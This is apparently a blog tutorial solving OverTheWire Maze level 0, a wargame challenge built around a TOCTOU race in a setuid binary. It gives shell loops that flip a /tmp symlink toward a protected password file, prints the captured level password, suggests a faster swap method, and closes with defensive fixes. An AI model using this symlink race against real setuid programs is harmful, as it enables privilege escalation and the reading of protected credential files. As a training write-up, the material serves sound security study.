---
title: "OverTheWire Maze — Level 0"
description: "A step by step tutorial for OverTheWire Maze Level 0."
pubDate: "2025-02-24"
slug: "overTheWire-Maze-Level-0"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 0
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "race-condition", "linux", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze0.html"
comments: true
readingTime: 4
---

## Login

```bash
ssh maze0@maze.labs.overthewire.org -p 2225
# password: maze0
```

Once logged in, you will find the binary **/maze/maze0** and need to exploit it.

![ssh](/assets/images/maze/level-0/ssh.jpg)
---

## Task

The program `maze0` checks for a specific file under `/tmp` and prints its contents if accessible.
Decompiled pseudocode (simplified):

```c
int main() {
  char buf[20];
  memset(buf, 0, 20);

  if (access("/tmp/128ecf542a35ac5270a87dc740918404", 4) == 0) {
    int fd = open("/tmp/128ecf542a35ac5270a87dc740918404", 0);
    if (fd < 0) exit(-1);
    read(fd, buf, 19);
    write(1, buf, 19);
  }
  return 0;
}
```

So the program:

1. Checks if `/tmp/128ecf542a35ac5270a87dc740918404` exists and is readable.
2. Opens it and prints its contents.

We want it to read `/etc/maze_pass/maze1`, but `maze0` itself has higher privileges than us.

---

## A little bit of Theory

This level is a textbook demonstration of a **TOCTOU (Time-Of-Check-To-Time-Of-Use)** filesystem race condition in a setuid Linux program.

```text
  maze0 (ruid=maze0, euid=maze1)            Concurrent symlink-swap loop
  ──────────────────────────────            ────────────────────────────
  1. access("/tmp/128ecf...", R_OK)
     └─ kernel checks REAL UID (maze0) ◀─── link points to readable file (maze0)
     └─ returns 0 (allowed!)
                                       ◀─── ln -sf /etc/maze_pass/maze1 /tmp/128ecf...
  2. open("/tmp/128ecf...", O_RDONLY)
     └─ kernel checks EFFECTIVE UID (maze1) ─▶ opens /etc/maze_pass/maze1!
  3. read(fd, buf, 19) & write(1, buf, 19) ─▶ prints maze1 password
```

* **Why `access()` and `open()` disagree on permissions:** By POSIX specification, `access(path, R_OK)` deliberately checks permissions against the process's **real UID (`ruid`)**, whereas `open(path, O_RDONLY)` enforces permissions against the **effective UID (`euid`)**. Authors of setuid binaries often call `access()` thinking they are asking, *"Should the unprivileged caller be allowed to read this path?"*
* **Why path-based checks are never atomic:** Even if both syscalls take the exact same filename string, Linux resolves the path independently on every syscall. Between the return of `access()` and the VFS lookup inside `open()`, the OS scheduler can preempt `maze0` and let another process atomically replace the symlink inside world-writable `/tmp` via `rename()` (which is what `ln -sf` performs under the hood).
* **Companion inspection (`strace` & `objdump`):** Running `objdump -d -M intel /maze/maze0` shows the back-to-back calls to `access@plt` and `open@plt` referencing the same static `/tmp/128ecf542a35ac5270a87dc740918404` string in `.rodata`—instantly flagging a classic TOCTOU window.

---

## Solution

We’ll use two loops in parallel:

**Script 1: spam the vulnerable binary**

```bash
while true; do
    /maze/maze0
done
```

**Script 2: flip the symlink rapidly**

```bash
while true; do
    ln -sf /etc/maze_pass/maze0 /tmp/128ecf542a35ac5270a87dc740918404
    ln -sf /etc/maze_pass/maze1 /tmp/128ecf542a35ac5270a87dc740918404
done
```

Explanation:

* `ln -sf` creates a symbolic link (overwrite if exists).
* We alternate between a file we can read (`maze0`) and the target password file (`maze1`).
* Running both scripts together will eventually hit the right timing.

After a few tries, the program will print the contents of `/etc/maze_pass/maze1`.

**Password obtained:**

```
hashaachon
```

---

## Troubleshooting

* If nothing prints: make sure both loops are running in separate terminals.
* If `/tmp/...` path disappears: just recreate it with `ln -sf`.
* Race conditions are probabilistic — patience is part of the timing window.
* **Faster atomic swap alternative:** Because spawning `ln` forks a new process on every iteration, a tiny C loop calling `renameat2()` with `RENAME_EXCHANGE` (or alternating `symlink()`/`rename()`) swaps the two paths thousands of times per second with far less CPU overhead.

---

## Defensive Takeaway: Eliminating TOCTOU in Setuid Programs

The `access()` man page explicitly warns against this exact pattern. To make file access safe across privilege boundaries in Linux:

* **Drop privileges *before* opening:** Temporarily lower `euid` to `ruid` (`seteuid(getuid())`), call `open()` once to obtain a file descriptor, and inspect the open handle via `fstat(fd, ...)` rather than re-resolving a path string.
* **Use descriptor-relative & anti-symlink flags:** Open directories with `O_DIRECTORY | O_NOFOLLOW` and child files via `openat(dirfd, name, O_RDONLY | O_NOFOLLOW)`.
* **Kernel protection (`fs.protected_symlinks=1`):** Modern Linux kernels enable `fs.protected_symlinks=1` by default, preventing processes from following symlinks created by another user inside sticky world-writable directories like `/tmp`.

---

**Congrats 🎉** You now have the password for **maze1** and can move to the next level.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

